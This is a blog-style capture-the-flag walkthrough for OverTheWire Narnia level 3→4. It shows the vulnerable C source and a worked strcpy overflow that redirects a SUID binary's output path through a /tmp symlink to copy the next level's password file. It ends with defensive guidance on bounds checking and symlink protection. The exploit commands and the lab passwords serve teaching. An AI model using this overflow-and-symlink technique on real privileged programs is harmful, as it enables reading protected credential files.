---
title: "OverTheWire Narnia — Level 3 → 4"
description: "A step by step tutorial for OverTheWire Narnia Level 3 → 4."
pubDate: "2024-06-13"
slug: "overTheWire-Narnia-Level-3-to-4"
category: "Pwn"
series: "narnia"
seriesOrder: 4
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "race-condition", "suid", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia4.html"
comments: true
readingTime: 6
---

## Login

Use the password from Level 2 → 3 (`vaequeezee` in my run):

```bash
ssh narnia3@narnia.labs.overthewire.org -p 2226
# password: vaequeezee
```

---

## Task

Binary to exploit: **`/narnia/narnia3`**

It takes a filename as an argument and copies its first 31 bytes (`sizeof(buf) - 1`) to a destination file. By default the destination file is **`/dev/null`**, which discards the output. Because the program copies `argv[1]` into a 32-byte stack buffer using **unbounded `strcpy`**, we can overflow straight into the adjacent destination-path buffer (`ofile`) and redirect where those bytes are written—without needing shellcode or a saved return address (`RET`) overwrite.

---

## Under the hood: stack layout & SUID file permissions

Even though `ofile[16]` is declared *before* `ifile[32]` in `main`, on 32-bit x86 the compiler lays `ofile` out at a **higher** virtual stack address than `ifile`. Because the stack grows downward (`high -> low`) while `strcpy` writes bytes upward (`low -> high`), copying more than 32 bytes into `ifile` spills straight into `ofile`:

```text
Low addresses                                           High addresses
+--------------+-----------------+------------------+--------+--------+
| buf[32]      | ifile[32]       | ofile[16]        | EBP(4) | RET(4) |
+--------------+-----------------+------------------+--------+--------+
                 --- strcpy(ifile, argv[1]) writes low -> high --->
```

Several C-string and Linux kernel details govern how this behaves:

* **Overlapping buffers (`ifile` vs `ofile`):** `strcpy(ifile, argv[1])` writes one contiguous NUL-terminated string starting at `ifile`. There is no `\0` inserted at byte 32, so `ifile` spans `[0 .. end]` while `ofile` starts at `ifile + 32` (`[32 .. end]`). Both pathnames share the suffix from offset 32 onward.
* **`O_RDWR` without `O_CREAT`:** Notice `open(ofile, O_RDWR)` does *not* include `O_CREAT`. The destination file must already exist and be writable, or `open` returns `-1` and exits.
* **SUID `euid` & VFS checks:** `/narnia/narnia3` has the `setuid` bit set and is owned by `narnia4`. When run directly via `execve`, the process keeps `ruid = narnia3` and gets `euid = narnia4`. The Linux VFS checks `open(ifile, O_RDONLY)` against `euid = narnia4` (permitting reads of `/etc/narnia_pass/narnia4`), and also checks `open(ofile, O_RDWR)` against `euid = narnia4` (so our target file under `/tmp` needs permissive write rights such as `chmod 777` or `666`).
* **Keep the destination path concise:** Because `ofile` is 16 bytes wide, suffixes longer than 15 characters (+ `\0`) spill past `ofile` toward adjacent stack slots (`ifd`/`ofd` or saved frame metadata), which is why verifying offsets in GDB matters.

### Companion inspection & debugger caveat

Before attaching GDB, run `objdump -d -M intel /narnia/narnia3` (or `readelf -s` / `strings`) to find the exact instruction address right before `call open@plt` for `ofile` instead of relying blindly on `*main+93`. Also note that `ptrace` (used by `gdb`, `strace`, and `ltrace`) causes the kernel to drop `setuid` elevation: inside GDB, `open("/etc/narnia_pass/narnia4", O_RDONLY)` fails with `EACCES` because `euid` stays `narnia3`. Test your padding and file redirection against a readable dummy file in `/tmp` inside GDB, then run `/narnia/narnia3` directly in your shell to capture the real password.

* `ofile[16] = "/dev/null";` → destination filename buffer is **16 bytes** (`15` path characters plus NUL).
* `strcpy(ifile, argv[1]);` with **no bounds check** means supplying >32 bytes for `ifile` overflows into **`ofile`** before `open()` is called.
* Overwriting `ofile` lets us redirect **where the 31 copied bytes land** (`write(ofd, buf, sizeof(buf)-1)`).
* Trick: create a **symlink** and a world-writable target file under `/tmp` so the SUID binary reads `/etc/narnia_pass/narnia4` and writes it where `narnia3` can read it.

**Further reading**:

* `man 3 strcpy`, `man 2 open`, `man 2 execve`
* [Unsafe string handling in C](https://en.wikipedia.org/wiki/Buffer_overflow)
* Linux symlinks & sticky `/tmp` behavior (`ln -s`, `man 5 proc`)

---

## Source Code

```c
int main(int argc, char **argv){
    int ifd, ofd;
    char ofile[16] = "/dev/null";
    char ifile[32];
    char buf[32];

    if(argc != 2){
        printf("usage, %s file, will send contents of file 2 /dev/null\n",argv[0]);
        exit(-1);
    }

    strcpy(ifile, argv[1]);
    if((ofd = open(ofile,O_RDWR)) < 0 ){
        printf("error opening %s\n", ofile);
        exit(-1);
    }
    if((ifd = open(ifile, O_RDONLY)) < 0 ){
        printf("error opening %s\n", ifile);
        exit(-1);
    }

    read(ifd, buf, sizeof(buf)-1);
    write(ofd, buf, sizeof(buf)-1);
    printf("copied contents of %s to a safer place... (%s)\n",ifile,ofile);

    close(ifd);
    close(ofd);
    exit(1);
}
```

---

## Solution

### Step 1 — Trigger usage

```bash
./narnia3
# usage: ./narnia3 file, will send contents of file 2 /dev/null
```

Confirms we need to provide a filename.

---

### Step 2 — Overflow `ofile` in GDB

```bash
gdb /narnia/narnia3
(gdb) break *main+93     # right before open() of ofile
(gdb) run $(python3 -c 'print("A"*32 + "BBBB")')
```

Check `$eax` (passed as the pathname pointer to `open(ofile, O_RDWR)` in 32-bit `cdecl`) → now points to `"BBBB"`. That confirms byte 32 is the exact boundary where `ofile` begins.
So after 32 chars, we control the output path.

---

### Step 3 — Craft exploit path

We want to overwrite `/dev/null` with a **custom path** under `/tmp`.

```bash
mkdir -p /tmp/FOOBARFOOBARFOO/tmp
ln -s /etc/narnia_pass/narnia4 /tmp/FOOBARFOOBARFOO/tmp/ax
touch /tmp/ax
chmod 777 /tmp/ax
```

---

### Step 4 — Run the exploit

```bash
./narnia3 $(python3 -c 'print("A"*32 + "/tmp/FOOBARFOOBARFOO/tmp/ax")')
```

The program writes the contents of `/etc/narnia_pass/narnia4` into `/tmp/ax`.

---

### Step 5 — Read the password

```bash
cat /tmp/ax
# thaenohtai  (example from my run)
```

Boom 🎉 we got the next password.

---

## Password

```
thaenohtai
```

---

## Troubleshooting

* **Segmentation fault immediately** → You used too many/few padding bytes. The correct offset is **32**.
* **Permission denied writing file** → Ensure your target is writable (e.g., `/tmp` with `chmod 777`).
* **Garbage output or `error opening ...`** → Double-check that your symlink points to the actual `/etc/narnia_pass/narnia4`, that the output file already exists (`O_RDWR` will not create it), and that you are running `/narnia/narnia3` directly outside GDB (remember `gdb`/`strace`/`ltrace` drop `setuid` elevation).

---

## Defensive takeaway: why canaries alone wouldn't save this

What makes `narnia3` instructive from a defensive engineering standpoint is that it is an **intra-frame data corruption** bug rather than a control-flow hijack. Even if you compiled this binary with `-fstack-protector-strong` (stack canaries) and `NX` (non-executable stack), the exploit still works: stack canaries are only verified right before `main` executes `ret`, whereas `ofile` is overwritten and passed to `open()` *within the same stack frame* long before `main` returns.

Preventing this bug class requires fixing both the string handling and the privileged file operations:

* **Compile-time & runtime bounds checking:** Replace `strcpy` with `snprintf` or an explicit `strnlen` check against `sizeof(ifile)`. Compiling with `-D_FORTIFY_SOURCE=2` (or `3`) also turns `strcpy` into `__strcpy_chk`, which knows `sizeof(ifile) == 32` at compile time and aborts on the 33rd byte before `open()` ever runs.
* **Safe SUID file I/O:** Privileged binaries should drop effective privileges (`seteuid(getuid())`) before opening user-controlled paths, use `O_NOFOLLOW` to refuse symlinks, and avoid trusting paths inside world-writable directories.
* **Kernel sticky-directory hardening:** Modern Linux kernels enable `fs.protected_symlinks=1` and `fs.protected_regular=1` by default, blocking SUID programs from following untrusted symlinks or writing to existing world-writable files they do not own in sticky directories like `/tmp`.

---

## Copy-paste quick run

```bash
ssh narnia3@narnia.labs.overthewire.org -p 2226
# password: vaequeezee

cd /narnia
mkdir -p /tmp/FOOBARFOOBARFOO/tmp
ln -s /etc/narnia_pass/narnia4 /tmp/FOOBARFOOBARFOO/tmp/ax
touch /tmp/ax
chmod 777 /tmp/ax

./narnia3 $(python3 -c 'print("A"*32 + "/tmp/FOOBARFOOBARFOO/tmp/ax")')
cat /tmp/ax
```

---

**Congrats 🎉** You exploited a **strcpy overflow** to redirect file writes and captured the password for **narnia4**. Onward to **Level 4 → 5**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

